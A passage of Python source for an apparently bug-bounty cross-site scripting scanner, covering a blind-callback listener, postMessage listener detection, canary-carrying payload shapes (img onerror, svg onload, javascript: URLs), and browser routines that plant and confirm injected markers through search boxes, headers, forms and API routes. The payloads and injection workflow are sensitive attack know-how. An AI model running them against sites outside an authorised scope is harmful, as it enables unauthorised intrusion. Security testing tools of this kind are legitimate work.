        self.callbacks: list[dict[str, Any]] = []
        self._lock = threading.Lock()
        self._server: http.server.ThreadingHTTPServer | None = None
        self._thread: threading.Thread | None = None

    @property
    def base_url(self) -> str:
        return f"http://127.0.0.1:{self.port}"

    def start(self) -> None:
        listener = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def _handle(self) -> None:
                parts = urlsplit(self.path)
                nonce = parts.path.strip("/").split("/")[0]
                if nonce.endswith(".js"):
                    nonce = nonce[:-3]
                params = dict(parse_qsl(parts.query))
                record = {
                    "nonce": nonce,
                    "path": parts.path,
                    "source_ip": self.client_address[0],
                    "user_agent": self.headers.get("User-Agent", "")[:200],
                    "domain": params.get("d", "")[:200],
                    "location": params.get("l", "")[:500],
                    "title": params.get("t", "")[:200],
                    "referrer": params.get("r", "")[:500],
                    "timestamp": datetime.now(timezone.utc).isoformat(),
                }
                with listener._lock:
                    listener.callbacks.append(record)
                    if listener.state_path is not None:
                        listener.state_path.parent.mkdir(
                            parents=True, exist_ok=True)
                        with listener.state_path.open(
                                "a", encoding="utf-8") as fh:
                            fh.write(json.dumps(
                                {"kind": "callback", **record}) + "\n")
                body = b"/* lasr blind callback */"
                self.send_response(200)
                self.send_header("Content-Type", "application/javascript")
                self.send_header("Access-Control-Allow-Origin", "*")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                if self.command != "HEAD":
                    self.wfile.write(body)

            do_GET = _handle
            do_POST = _handle
            do_HEAD = _handle

            def log_message(self, *_args: Any) -> None:
                pass

        self._server = http.server.ThreadingHTTPServer(
            ("127.0.0.1", self.port), Handler)
        self.port = self._server.server_address[1]
        self._thread = threading.Thread(
            target=self._server.serve_forever, daemon=True,
            name="lasr-oob-listener")
        self._thread.start()

    def stop(self) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None

    def matched(self, nonce: str) -> dict[str, Any] | None:
        with self._lock:
            for record in self.callbacks:
                if record["nonce"] == nonce:
                    return dict(record)
        return None


_MESSAGE_LISTENER_RE = re.compile(
    r"addEventListener\s*\(\s*['\"]message['\"]|onmessage\s*=")


def mine_message_listeners(text: str) -> dict[str, Any]:
    """Bundle heuristic: message listeners + origin-check presence."""
    listeners = len(_MESSAGE_LISTENER_RE.findall(text or ""))
    origin_check = bool(re.search(
        r"\.origin\s*(===|!==|==|!=)|\.origin\.includes|"
        r"allowedOrigins|trustedOrigins", text or ""))
    sink = bool(re.search(
        r"innerHTML|outerHTML|document\.write|insertAdjacentHTML|"
        r"dangerouslySetInnerHTML|bypassSecurityTrustHtml",
        text or ""))
    return {"listeners": listeners, "origin_check": origin_check,
            "sink_hint": sink}


def postmessage_shapes(nonce: str) -> list[dict[str, Any]]:
    """Payload shapes for postMessage listeners, canary embedded."""
    from .browser import xss_canary_js
    html = f"<img src=x onerror=\"{xss_canary_js(nonce)}\">"
    svg = f"<svg onload=\"{xss_canary_js(nonce)}\">"
    shapes: list[dict[str, Any]] = [
        {"shape": "string-html", "message": html},
        {"shape": "string-svg", "message": svg},
        {"shape": "json-string",
         "message": json.dumps({"html": html, "content": html,
                                "message": html, "data": html})},
    ]
    for key in ("html", "content", "message", "data", "url",
                "redirect"):
        value = (f"javascript:{xss_canary_js(nonce)}"
                 if key in ("url", "redirect") else html)
        shapes.append({"shape": f"object-{key}",
                       "message": {key: value, "type": "lasr-probe"}})
    return shapes


HEADER_POINTS = (
    "User-Agent", "Referer", "X-Forwarded-For", "X-Forwarded-Host",
    "Accept-Language",
)
COOKIE_PROBE_NAMES = ("lasr_probe", "lang", "theme", "currency")
_SESSION_COOKIE_RE = re.compile(
    r"sess|auth|token|jwt|sid|login|csrf|xsrf", re.IGNORECASE)


def _session_like_cookie(name: str) -> bool:
    return bool(_SESSION_COOKIE_RE.search(name or ""))


def _render_marker_js(marker: str, plant_id: Any = None) -> str:
    """JS: is the marker in the rendered DOM, plus detail links.

    Leaf-element text/attributes are checked first (precise landing
    context), then visible body text (marker split across inline
    elements). Same-origin links carrying the plant id or marker are
    returned as detail-route candidates for the caller to visit.
    """
    return (
        "() => { const m = " + json.dumps(marker) + ";"
        " const pid = " + json.dumps(
            "" if plant_id is None else str(plant_id)) + ";"
        " let best = null;"
        " for (const el of document.querySelectorAll('*')) {"
        "   const attrs = Array.from(el.attributes || [])"
        "     .map(a => a.name + '=' + a.value).join(' ');"
        "   const val = ('value' in el) ? String(el.value || '') : '';"
        "   const text = el.children.length === 0"
        "     ? (el.textContent || '') : '';"
        "   const hay = text + ' ' + attrs + ' ' + val;"
        "   if (hay.includes(m)) {"
        "     const item = {tag: el.tagName.toLowerCase(),"
        "       id: el.id || null,"
        "       snippet: hay.trim().slice(0, 160), size: hay.length};"
        "     if (!best || item.size < best.size) best = item;"
        "   }"
        " }"
        " if (!best && document.body"
        "     && (document.body.innerText || '').includes(m)) {"
        "   best = {tag: 'body', id: null, snippet: '', size: 0};"
        " }"
        " const links = [];"
        " for (const a of document.querySelectorAll('a[href]')) {"
        "   try { const u = new URL(a.href, location.href);"
        "     if (u.origin !== location.origin) continue;"
        "     const seg = u.pathname.split('/').concat("
        "       (u.hash || '').split('/'));"
        "     if ((pid && seg.includes(pid))"
        "         || u.href.includes(m)) links.push(u.href);"
        "   } catch (e) {}"
        "   if (links.length >= 5) break;"
        " }"
        " return {found: best, detail_links: links,"
        "   url: location.href}; }")


def _render_click_js() -> str:
    """JS: click one pagination/load-more/carousel-next control.

    Only visible, enabled controls whose label looks like paging are
    clicked. Destructive or transactional labels (delete, logout,
    payment, checkout, buy, submit-order shapes) are never clicked,
    and javascript: links are skipped.
    """
    return (
        "() => {"
        " const bad = /(delete|remove|logout|log out|sign out|payment|"
        "checkout|buy|purchase|place order|confirm order|cancel)/i;"
        " const good = /(load more|show more|more results|more items|"
        "view more|see more|next|older|load older|show older)/i;"
        " const visible = el => { const r = el.getBoundingClientRect();"
        "   const s = getComputedStyle(el);"
        "   return r.width > 0 && r.height > 0"
        "     && s.display !== 'none' && s.visibility !== 'hidden'"
        "     && !el.disabled"
        "     && el.getAttribute('aria-disabled') !== 'true'; };"
        " const label = el => [el.innerText || el.textContent || '',"
        "   el.getAttribute('aria-label') || '', el.title || '',"
        "   el.className || '', el.id || ''].join(' ');"
        " const sels = ['.g-nav-next', '[aria-label*=next i]',"
        "   '.carousel-control-next', '.slick-next',"
        "   '[class*=load-more i]', '[class*=loadmore i]',"
        "   '[class*=show-more i]', '[rel=next]'];"
        " for (const sel of sels) {"
        "   for (const el of document.querySelectorAll(sel)) {"
        "     if (!visible(el) || bad.test(label(el))) continue;"
        "     const href = el.getAttribute('href') || '';"
        "     if (/^javascript:/i.test(href)) continue;"
        "     el.click(); return {clicked: sel,"
        "       label: label(el).trim().slice(0, 80)};"
        "   }"
        " }"
        " for (const el of document.querySelectorAll("
        "     'button, a, [role=button], input[type=button]')) {"
        "   if (!visible(el)) continue;"
        "   const text = label(el);"
        "   if (bad.test(text) || !good.test(text)) continue;"
        "   const href = el.getAttribute('href') || '';"
        "   if (/^javascript:/i.test(href)) continue;"
        "   el.click(); return {clicked: 'label',"
        "     label: text.trim().slice(0, 80)};"
        " }"
        " return null; }")


def _render_search_js(term: str) -> str:
    """JS: type the term into a search/filter input and submit it.

    Only inputs that look like search/filter (type, name, id,
    placeholder, aria-label, role, or form action) are used, never
    credential or identity fields. POST forms are filled and given
    input/change/Enter events but not submitted, so the probe does
    not create records through a search box.
    """
    return (
        "() => { const term = " + json.dumps(term) + ";"
        " const hint = /(search|filter|query|keyword|find)/i;"
        " const bad = /(pass|email|user|login|token|otp|code)/i;"
        " const visible = el => { const r = el.getBoundingClientRect();"
        "   const s = getComputedStyle(el);"
        "   return r.width > 0 && r.height > 0"
        "     && s.display !== 'none' && s.visibility !== 'hidden'"
        "     && !el.disabled && !el.readOnly; };"
        " let target = null;"
        " for (const el of document.querySelectorAll("
        "     'input, [role=searchbox]')) {"
        "   const type = (el.getAttribute('type') || 'text')"
        "     .toLowerCase();"
        "   if (!['search', 'text', ''].includes(type)) continue;"
        "   if (!visible(el)) continue;"
        "   const form = el.closest('form');"
        "   const meta = [el.name || '', el.id || '',"
        "     el.placeholder || '',"
        "     el.getAttribute('aria-label') || '',"
        "     el.className || '', type,"
        "     form ? (form.action || '') : '',"
        "     form ? (form.getAttribute('role') || '') : '']"
        "     .join(' ');"
        "   if (bad.test(meta)) continue;"
        "   if (type === 'search'"
        "       || el.getAttribute('role') === 'searchbox'"
        "       || hint.test(meta)) { target = el; break; }"
        " }"
        " if (!target) return null;"
        " target.focus();"
        " const proto = target instanceof HTMLTextAreaElement"
        "   ? HTMLTextAreaElement.prototype"
        "   : HTMLInputElement.prototype;"
        " const setter = Object.getOwnPropertyDescriptor("
        "   proto, 'value');"
        " if (setter && setter.set) setter.set.call(target, term);"
        " else target.value = term;"
        " target.dispatchEvent(new Event('input', {bubbles: true}));"
        " target.dispatchEvent(new Event('change', {bubbles: true}));"
        " const form = target.closest('form');"
        " let submitted = false;"
        " const scope = form || target.parentElement || document;"
        " for (const btn of scope.querySelectorAll("
        "     'button, input[type=submit], [role=button]')) {"
        "   const text = [btn.innerText || btn.value || '',"
        "     btn.getAttribute('aria-label') || ''].join(' ');"
        "   if (/(search|filter|apply|find|go)/i.test(text)"
        "       && !/(delete|logout|payment|checkout)/i.test(text)) {"
        "     btn.click(); submitted = true; break;"
        "   }"
        " }"
        " if (!submitted && form) {"
        "   const method = (form.method || 'get').toLowerCase();"
        "   if (method === 'get' && form.requestSubmit) {"
        "     form.requestSubmit(); submitted = true;"
        "   }"
        " }"
        " if (!submitted) {"
        "   for (const kind of ['keydown', 'keypress', 'keyup']) {"
        "     target.dispatchEvent(new KeyboardEvent(kind,"
        "       {key: 'Enter', code: 'Enter', keyCode: 13,"
        "        bubbles: true}));"
        "   }"
        " }"
        " return {searched: true, submitted: submitted,"
        "   name: target.name || target.id || ''}; }")


def _render_network_js(marker: str,
                       known_api_paths: list[str] | None = None,
                       urls: list[str] | None = None) -> str:
    """JS: re-fetch this route's API resources, check for the marker.

    With ``urls`` empty, candidate resources come from the page's own
    performance entries (fetch/XHR the route actually loaded), which
    is what makes a hit route correlation rather than a guess. With
    explicit ``urls`` it is a cache refresh for known read endpoints.
    Same-origin GET only, capped, cache reload so a stale HTTP cache
    entry cannot hide a fresh plant. A bearer token already in local
    storage is attached in-page and never returned.
    """
    return (
        "async () => { const marker = " + json.dumps(marker) + ";"
        " const known = " + json.dumps(list(known_api_paths or [])) + ";"
        " const explicit = " + json.dumps(list(urls or [])) + ";"
        " let candidates = explicit.slice(0, 3);"
        " if (!candidates.length) {"
        "   const seen = new Set();"
        "   for (const e of performance.getEntriesByType('resource')) {"
        "     let u; try { u = new URL(e.name, location.href); }"
        "     catch (err) { continue; }"
        "     if (u.origin !== location.origin) continue;"
        "     const apiish = e.initiatorType === 'fetch'"
        "       || e.initiatorType === 'xmlhttprequest'"
        "       || u.pathname.includes('/api/')"
        "       || u.pathname.endsWith('.json');"
        "     if (!apiish || seen.has(u.href)) continue;"
        "     if (/(logout|delete|remove|mark-read|consume|redeem)/i"
        "         .test(u.pathname)) continue;"
        "     seen.add(u.href); candidates.push(u.href);"
        "     if (candidates.length >= 8) break;"
        "   }"
        " }"
        " const headers = {'Accept': 'application/json'};"
        " try { for (const k of ['token', 'access_token',"
        "        'auth_token']) {"
        "   const v = localStorage.getItem(k);"
        "   if (v && v.length > 10) {"
        "     headers['Authorization'] = 'Bearer ' + v; break; }"
        " } } catch (e) {}"
        " const out = [];"
        " for (const href of candidates) {"
        "   let u; try { u = new URL(href, location.href); }"
        "   catch (e) { continue; }"
        "   if (u.origin !== location.origin) continue;"
        "   try {"
        "     const r = await fetch(u.href, {method: 'GET',"
        "       credentials: 'include', cache: 'reload',"
        "       headers: headers});"
        "     const text = (await r.text()).slice(0, 200000);"
        "     out.push({url: u.href, path: u.pathname,"
        "       status: r.status,"
        "       contains_marker: marker ? text.includes(marker)"
        "         : false,"
        "       known: known.includes(u.pathname)});"
        "   } catch (e) {"
        "     out.push({url: u.href, path: u.pathname, status: 0,"
        "       contains_marker: false,"
        "       known: known.includes(u.pathname)});"
        "   }"
        " }"
        " return out; }")


class BrowserConfirmer:
    """Confirm execution with the real Camoufox browser via xss_probe."""

    def __init__(self, *, scope: HuntScope, workspace: Path,
                 identify: tuple[str, str] = ("X-Bug-Bounty", "Ini-Amin"),
                 allow_private: bool = False,
                 proxy_url: str = ""):
        from .browser import BrowserTool
        from .network_guard import NetworkGuard
        from .store import EventStore

        workspace.mkdir(parents=True, exist_ok=True)
        self.workspace = workspace
        self._store = EventStore(workspace / "lasr-xss-scan.db")
        self._tool = BrowserTool(
            store=self._store, run_id="xss-scan", workspace=workspace,
            scope=scope, identify=identify,
            proxy_url=proxy_url or None,
            network_guard=NetworkGuard(allow_private=allow_private))

    _CTX = {"role": "xss-scan", "intent_id": "xss-scan"}

    def _fresh_tab(self, url: str | None = None) -> str | None:
        # Fragment-only navigation on an already-bootstrapped SPA may
        # not re-run the route component (Juice Shop search kept the
        # stale query), and bouncing through the root route has the
        # same problem when root is the same component. A fresh tab
        # per DOM probe is the reliable reset.
        args: dict[str, Any] = {"action": "new_tab"}
        if url:
            args["url"] = url
        result = self._tool.execute(args, dict(self._CTX)) or {}
        return result.get("tab_id")

    def _close_tab(self, tab_id: str | None) -> None:
        if tab_id:
            try:
                self._tool.execute(
                    {"action": "close_tab", "tab_id": tab_id},
                    dict(self._CTX))
            except Exception:
                pass

    def discover(self, url: str, wait_ms: int = 900) -> dict[str, Any]:
        """Rendered discovery: goto, then links, forms, network URLs."""
        goto = self._tool.execute({"action": "goto", "url": url},
                                  dict(self._CTX)) or {}
        if wait_ms:
            time.sleep(wait_ms / 1000.0)
        links = self._tool.execute({"action": "links"}, dict(self._CTX)) or {}
        forms = self._tool.execute({"action": "forms"}, dict(self._CTX)) or {}
        network = list(goto.get("network") or [])
        net = self._tool.execute({"action": "network", "limit": 100},
                                 dict(self._CTX)) or {}
        network.extend(net.get("records") or [])
        return {"url": goto.get("url") or url, "error": goto.get("error"),
                "links": links.get("links") or [],
                "forms": forms.get("forms") or [],
                "network_urls": [r.get("url") for r in network
                                 if isinstance(r, dict) and r.get("url")]}

    def _eval_result(self, tab_id: str, js: str) -> Any:
        result = self._tool.execute(
            {"action": "eval", "js": js, "tab_id": tab_id},
            dict(self._CTX)) or {}
        if result.get("error"):
            raise RuntimeError(str(result.get("error")))
        return result.get("result")

    def marker(self, url: str, marker: str, reset_url: str | None = None,
               wait_ms: int = 900,
               advance_clicks: int = 0) -> dict[str, Any]:
        """Navigate with a marker; report whether it lands in the DOM."""
        tab_id = self._fresh_tab(url)
        if not tab_id:
            return {"landed": None, "context": None,
                    "error": "browser_unavailable"}
        try:
            if wait_ms:
                time.sleep(wait_ms / 1000.0)
            result: Any = None
            for _step in range(max(0, advance_clicks) + 1):
                result = self._eval_result(
                    tab_id, _render_marker_js(marker))
                found = (result.get("found")
                         if isinstance(result, dict) else None)
                if isinstance(found, dict) and found.get("tag"):
                    break
                if _step >= advance_clicks:
                    break
                if not self._eval_result(tab_id, _render_click_js()):
                    break
                time.sleep(0.45)
        except Exception as exc:
            return {"landed": None, "context": None,
                    "error": f"{type(exc).__name__}: {exc}"}
        finally:
            self._close_tab(tab_id)
        found = result.get("found") if isinstance(result, dict) else None
        if isinstance(found, dict) and found.get("tag"):
            return {"landed": True,
                    "context": {"tag": found.get("tag"),
                                "id": found.get("id"),
                                "snippet": found.get("snippet")},
                    "detail_links": result.get("detail_links") or [],
                    "error": None}
        return {"landed": False, "context": None,
                "detail_links": (result.get("detail_links") or []
                                 if isinstance(result, dict) else []),
                "error": None}

    def render_marker(self, url: str, marker: str,
                      wait_ms: int = 900,
                      max_interactions: int = 12,
                      plant_id: Any = None,
                      known_api_paths: list[str] | None = None
                      ) -> dict[str, Any]:
        """Viewer render search on one route.

        Order: DOM marker, network-response correlation (re-fetch the
        API resources this route loaded; a marker hit makes the route
        a candidate and the cache-reload fetch plus a page reload
        gives the DOM a fresh chance), search/filter with the
        marker, then pagination/load-more clicks. The interaction
        plan that landed the marker is returned so payload
        confirmation and the negative control replay the same steps.
        """
        interaction: dict[str, Any] = {
            "search": False, "clicks": 0,
            "network_correlated": False, "api_paths": []}
        tab_id = self._fresh_tab(url)
        if not tab_id:
            return {"landed": None, "context": None,
                    "interaction": interaction, "detail_links": [],
                    "error": "browser_unavailable"}
        budget = max(0, min(30, int(max_interactions)))
        try:
            if wait_ms:
                time.sleep(wait_ms / 1000.0)

            def probe() -> dict[str, Any]:
                result = self._eval_result(
                    tab_id, _render_marker_js(marker, plant_id))
                return result if isinstance(result, dict) else {}

            current = probe()
            found = current.get("found")
            if not (isinstance(found, dict) and found.get("tag")):
                network = self._eval_result(
                    tab_id,
                    _render_network_js(marker, known_api_paths))
                hits = [r for r in (network or [])
                        if isinstance(r, dict)
                        and r.get("contains_marker")]
                if hits:
                    interaction["network_correlated"] = True
                    interaction["api_paths"] = [
                        str(r.get("path")) for r in hits[:3]]
                    self._tool.execute(
                        {"action": "goto", "url": url,
                         "tab_id": tab_id}, dict(self._CTX))
                    if wait_ms:
                        time.sleep(wait_ms / 1000.0)
                    current = probe()
                    found = current.get("found")
            if not (isinstance(found, dict) and found.get("tag")) \
                    and budget > 0:
                searched = self._eval_result(
                    tab_id, _render_search_js(marker))
                if searched:
                    interaction["search"] = True
                    budget -= 1
                    time.sleep(max(0.45, wait_ms / 2000.0))
                    current = probe()
                    found = current.get("found")
            while not (isinstance(found, dict) and found.get("tag")) \
                    and budget > 0:
                clicked = self._eval_result(tab_id, _render_click_js())
                if not clicked:
                    break
                interaction["clicks"] += 1
                budget -= 1
                time.sleep(0.45)
                current = probe()
                found = current.get("found")
        except Exception as exc:
            return {"landed": None, "context": None,
                    "interaction": interaction, "detail_links": [],
                    "error": f"{type(exc).__name__}: {exc}"}
        finally:
            self._close_tab(tab_id)
        found_dict = found if isinstance(found, dict) else None
        landed = found_dict is not None and bool(found_dict.get("tag"))
        return {"landed": landed,
                "context": ({"tag": found_dict.get("tag"),
                             "id": found_dict.get("id"),
                             "snippet": found_dict.get("snippet")}
                            if (landed and found_dict is not None) else None),
                "interaction": interaction,
                "detail_links": current.get("detail_links") or [],
                "final_url": current.get("url"),
                "error": None}

    def render_confirm(self, url: str, nonce: str,
                       wait_ms: int = 750,
                       interaction: dict[str, Any] | None = None,
                       search_term: str | None = None,
                       api_urls: list[str] | None = None
                       ) -> dict[str, Any]:
        """Confirm execution on a render route, replaying its plan.

        First load goes through xss_probe (dialog/console capture).
        Then known API reads are cache-refreshed and the page is
        reloaded, search/filter runs with the search term (payload
        nonce, or the benign token for the negative control), and
        the recorded pagination clicks are replayed, checking the
        canary stamp after each step.
        """
        plan = interaction or {}
        tab_id = self._fresh_tab()
        if not tab_id:
            return {"executed": False, "signals": {},
                    "screenshot": None, "evidence_sha256": None,
                    "error": "browser_unavailable"}
        signals: dict[str, Any] = {"dialog": False, "console": False,
                                   "canary_window": False}
        screenshot = None
        evidence = None
        executed = False
        try:
            # With API reads to refresh, the reload below gets the
            # full settle wait; the first probe only needs a short
            # chance to execute from a fresh cache.
            first_wait = min(wait_ms, 400) if api_urls else wait_ms
            result = self._tool.execute(
                {"action": "xss_probe", "url": url, "nonce": nonce,
                 "wait_ms": first_wait, "tab_id": tab_id},
                dict(self._CTX)) or {}
            executed = bool(result.get("executed"))
            signals.update(result.get("signals") or {})
            shot = result.get("screenshot") or {}
            if shot.get("path"):
                screenshot = str(self.workspace / shot["path"])
            evidence = result.get("evidence_sha256")

            def canary() -> bool:
                value = self._eval_result(
                    tab_id,
                    "() => (document.documentElement"
                    ".getAttribute('data-lasr-xss')"
                    " || window.__lasr_xss || null)")
                return value == nonce

            if not executed and api_urls:
                self._eval_result(
                    tab_id, _render_network_js("", urls=api_urls[:3]))
                self._tool.execute(
                    {"action": "goto", "url": url, "tab_id": tab_id},
                    dict(self._CTX))
                if wait_ms:
                    time.sleep(wait_ms / 1000.0)
                executed = canary()
            if not executed and plan.get("search"):
                self._eval_result(
                    tab_id,
                    _render_search_js(search_term or nonce))
                time.sleep(max(0.45, wait_ms / 2000.0))
                executed = canary()
            clicks = max(0, min(30, int(plan.get("clicks") or 0)))
            for _step in range(clicks):
                if executed:
                    break
                if not self._eval_result(tab_id, _render_click_js()):
                    break
                time.sleep(0.45)
                executed = canary()
            if executed:
                signals["canary_window"] = True
                if not screenshot:
                    shot_result = self._tool.execute(
                        {"action": "screenshot", "tab_id": tab_id},
                        dict(self._CTX)) or {}
                    if shot_result.get("path"):
                        screenshot = str(
                            self.workspace / shot_result["path"])
                        evidence = shot_result.get("evidence_sha256")
        except Exception as exc:
            return {"executed": executed, "signals": signals,
                    "screenshot": screenshot,
                    "evidence_sha256": evidence,
                    "error": f"{type(exc).__name__}: {exc}"}
        finally:
            self._close_tab(tab_id)
        return {"executed": executed, "signals": signals,
                "screenshot": screenshot,
                "evidence_sha256": evidence, "error": None}

    def __call__(self, url: str, nonce: str,
                 reset_url: str | None = None,
                 wait_ms: int = 750,
                 advance_clicks: int = 0) -> dict[str, Any]:
        tab_id = self._fresh_tab() if reset_url else None
        probe_args: dict[str, Any] = {
            "action": "xss_probe", "url": url, "nonce": nonce,
            "wait_ms": wait_ms, "advance_clicks": advance_clicks}
        if tab_id:
            probe_args["tab_id"] = tab_id
        try:
            result = self._tool.execute(
                probe_args, {"role": "xss-scan", "intent_id": "xss-scan"})
        finally:
            self._close_tab(tab_id)
        screenshot = (result or {}).get("screenshot") or {}
        shot_path = screenshot.get("path")
        return {
            "executed": bool((result or {}).get("executed")),
            "signals": (result or {}).get("signals") or {},
            "screenshot": str(self.workspace / shot_path) if shot_path
                          else None,
            "evidence_sha256": (result or {}).get("evidence_sha256"),
            "error": (result or {}).get("error"),
        }

    def set_identity(self, cookies: list[dict[str, Any]],
                     origin_url: str | None = None,
                     local_storage: dict[str, str] | None = None
                     ) -> dict[str, Any]:
        """Swap shared-context cookies to one identity (values stay
        inside the browser call, never in reports). local_storage
        seeds SPA auth tokens the way the app stores them."""
        args: dict[str, Any] = {"action": "set_identity",
                                "cookies": cookies,
                                "local_storage": local_storage or {}}
        if origin_url:
            args["origin_url"] = origin_url
        return self._tool.execute(args, dict(self._CTX)) or {}

    def post_probe(self, page_url: str, action_url: str,
                   fields: list[tuple[str, str]], nonce: str,
                   wait_ms: int = 750) -> dict[str, Any]:
        tab_id = self._fresh_tab()
        try:
            result = self._tool.execute({
                "action": "xss_post_probe", "page_url": page_url,
                "action_url": action_url,
                "fields": [[k, v] for k, v in fields],
                "nonce": nonce, "wait_ms": wait_ms,
                "tab_id": tab_id}, dict(self._CTX)) or {}
        finally:
            self._close_tab(tab_id)
        screenshot = result.get("screenshot") or {}
        shot_path = screenshot.get("path")
        return {
            "executed": bool(result.get("executed")),
            "signals": result.get("signals") or {},
            "screenshot": str(self.workspace / shot_path) if shot_path
                          else None,
            "evidence_sha256": result.get("evidence_sha256"),
            "error": result.get("error"),
        }

    def header_probe(self, url: str, headers: dict[str, str],
                     nonce: str, wait_ms: int = 750) -> dict[str, Any]:
        tab_id = self._fresh_tab()
        try:
            result = self._tool.execute({
                "action": "xss_header_probe", "url": url,
                "headers": headers, "nonce": nonce,
                "wait_ms": wait_ms, "tab_id": tab_id},
                dict(self._CTX)) or {}
        finally:
            self._close_tab(tab_id)
        screenshot = result.get("screenshot") or {}
        shot_path = screenshot.get("path")
        return {
            "executed": bool(result.get("executed")),
            "signals": result.get("signals") or {},
            "screenshot": str(self.workspace / shot_path) if shot_path
                          else None,
            "evidence_sha256": result.get("evidence_sha256"),
            "error": result.get("error"),
        }

    def postmessage_probe(self, url: str, message: Any, nonce: str,
                          wait_ms: int = 1200) -> dict[str, Any]:
        tab_id = self._fresh_tab()
        try:
            result = self._tool.execute({
                "action": "xss_postmessage_probe", "url": url,
                "message": message, "nonce": nonce,
                "wait_ms": wait_ms, "tab_id": tab_id},
                dict(self._CTX)) or {}
        finally:
            self._close_tab(tab_id)
        screenshot = result.get("screenshot") or {}
        shot_path = screenshot.get("path")
        return {
            "executed": bool(result.get("executed")),
            "signals": result.get("signals") or {},
            "screenshot": str(self.workspace / shot_path) if shot_path
                          else None,
            "evidence_sha256": result.get("evidence_sha256"),
            "error": result.get("error"),
        }

    def close_tabs(self) -> None:
        """Close every open tab so the DOM lane gets the full tab cap."""
        try:
            listed = self._tool.execute({"action": "list_tabs"},
                                        dict(self._CTX)) or {}
        except Exception:
            return
        for tab in listed.get("tabs") or []:
            self._close_tab(tab.get("tab_id"))

    def close(self) -> None:
        self._tool.close()
        self._store.close()


def _is_private_host(host: str) -> bool:
    import ipaddress
    if host in ("localhost",):
        return True
    try:
        return ipaddress.ip_address(host).is_private or \
            ipaddress.ip_address(host).is_loopback
    except ValueError:
        return False


# --------------------------------------------------------------------------
# Scanner
# --------------------------------------------------------------------------

class XssScanner:
    def __init__(self, config: XssScanConfig, *,
                 fetcher: HttpFetcher | None = None,
                 confirmer: Confirmer | None = None,
                 dom_browser: Any | None = None):
        self.config = config
        self.scope = config.scope()
        identities: dict[str, Identity] = {}
        self._identity_local_storage: dict[str, dict[str, dict[str, str]]] = {}
        if config.identity_a:
            identities["A"] = parse_identity_spec(config.identity_a, "A")
            ls_a = _extract_identity_local_storage(config.identity_a)
            if ls_a:
                self._identity_local_storage["A"] = ls_a
        if config.identity_b:
            identities["B"] = parse_identity_spec(config.identity_b, "B")
            ls_b = _extract_identity_local_storage(config.identity_b)
            if ls_b:
                self._identity_local_storage["B"] = ls_b
        if config.register:
            identities.setdefault("A", Identity(name="A"))
            identities.setdefault("B", Identity(name="B"))
        self.identities = IdentityJar(identities) if identities else None
        self.planter = "A" if "A" in identities else None
        self.viewer = "B" if "B" in identities else None
        # Phase 4 state. Tokens/passwords live only in memory here and
        # in identity headers; reports carry labels and key names.
        self._api_paths_discovered: set[str] = set()
        self._spa_routes: list[str] = []
        self._api_endpoints: list[ApiEndpoint] = []
        self._api_tokens: dict[str, str] = {}
        self._api_user_ids: dict[str, Any] = {}
        self._api_accounts: list[dict[str, Any]] = []
        self._api_auth_note = ""
        self._api_config_data: dict[str, Any] = {}
        if config.api_config:
            try:
                loaded = json.loads(Path(config.api_config).read_text(
                    encoding="utf-8"))
                if isinstance(loaded, dict):
                    self._api_config_data = loaded
            except (OSError, ValueError) as exc:
                self._api_auth_note = f"api_config_unreadable: {exc}"
        self._browser_identity: str | None = "unset"
        self.fetcher = fetcher or HttpFetcher(
            scope=self.scope, identify=config.identify, rate=config.rate,
            max_requests=config.max_requests, timeout=config.timeout,
            identities=self.identities,
            proxy_url=config.proxy_url,
            tls_impersonate=config.tls_impersonate,
            user_agent=config.user_agent)
        if fetcher is not None and getattr(fetcher, "identities", None) \
                is None:
            fetcher.identities = self.identities
        self._post_forms: dict[tuple, PostForm] = {}
        self._upload_forms: dict[tuple, PostForm] = {}
        self._graphql_discovery: dict[str, Any] = {}
        self._ai_client: XssAiClient | None = None
        self._ai_calls_used = 0
        self._crawled_urls: list[str] = []
        self.plants: list[dict[str, Any]] = []
        self._confirmer = confirmer
        self._dom_browser = dom_browser
        self._own_confirmer: BrowserConfirmer | None = None
        self._seed_bodies: dict[str, str] = {}
        self.discovery: dict[str, Any] = {
            "bundles_fetched": 0, "bundle_bytes": 0,
            "routes_bundle": 0, "routes_rendered": 0,
            "routes_total": 0, "api_paths": 0,
            "rendered_links": 0, "rendered_forms": 0,
            "network_urls": 0, "routes": [], "route_params": {},
        }
        self.stats: dict[str, Any] = {
            "pages_crawled": 0, "injection_points": 0, "requests": 0,
            "browser_confirms": 0, "reflected": 0, "confirmed": 0,
            "suspect": 0, "skipped_out_of_scope": 0, "fetch_errors": 0,
            "budget_exhausted": False,
            "dom_points": 0, "dom_marker_probed": 0,
            "dom_marker_landed": 0, "dom_marker_inconclusive": 0,
            "dom_duplicate_sink": 0,
            "browser_navigations": 0,
            "post_forms": 0, "post_points": 0,
            "post_forms_skipped_multipart": 0,
            "post_forms_skipped_sensitive": 0,
            "stored_enabled": bool(config.stored),
            "stored_plants": 0, "stored_rendered": 0,
            "stored_confirmed": 0,
            "api_stored_enabled": bool(config.api_stored),
            "api_endpoints_discovered": 0, "api_content_endpoints": 0,
            "api_accounts_created": 0, "api_plants": 0,
            "api_rendered": 0, "api_confirmed": 0,
            "api_render_routes_checked": 0,
            "api_render_network_correlated": 0,
            "api_render_interactions": 0,
            "bypass_enabled": bool(config.bypass),
            "bypass_attempts": 0, "bypass_confirmed": 0,
            "waf_blocked_points": 0,
            "blind_enabled": bool(config.blind),
            "blind_plants": 0, "blind_callbacks": 0,
            "blind_confirmed": 0, "blind_pending": 0,
            "blind_poll_polls": 0,
            "postmessage_enabled": bool(config.postmessage),
            "postmessage_points": 0, "postmessage_confirmed": 0,
            "postmessage_skipped_no_listener": 0,
            "headers_enabled": bool(config.headers),
            "header_points": 0, "header_confirmed": 0,
            "header_stored_confirmed": 0,
            "graphql_enabled": bool(config.graphql_stored),
            "graphql_endpoints": 0, "graphql_mutations": 0,
            "graphql_plants": 0, "graphql_rendered": 0,
            "graphql_confirmed": 0,
            "upload_enabled": bool(config.upload),
            "upload_forms": 0, "upload_attempts": 0,
            "upload_plants": 0, "upload_confirmed": 0,
            "ai_fallback_enabled": bool(config.ai_fallback),
            "ai_calls": 0, "ai_attempts": 0, "ai_confirmed": 0,
        }
        self._points: dict[tuple[str, str, str], InjectionPoint] = {}
        self._bundle_message_info: dict[str, Any] = {
            "listeners": 0, "origin_check": False, "sink_hint": False}
        self.blind_plants: list[dict[str, Any]] = []
        self._blind_poll_error: str = ""
        self._oob_listener: OobListener | None = None
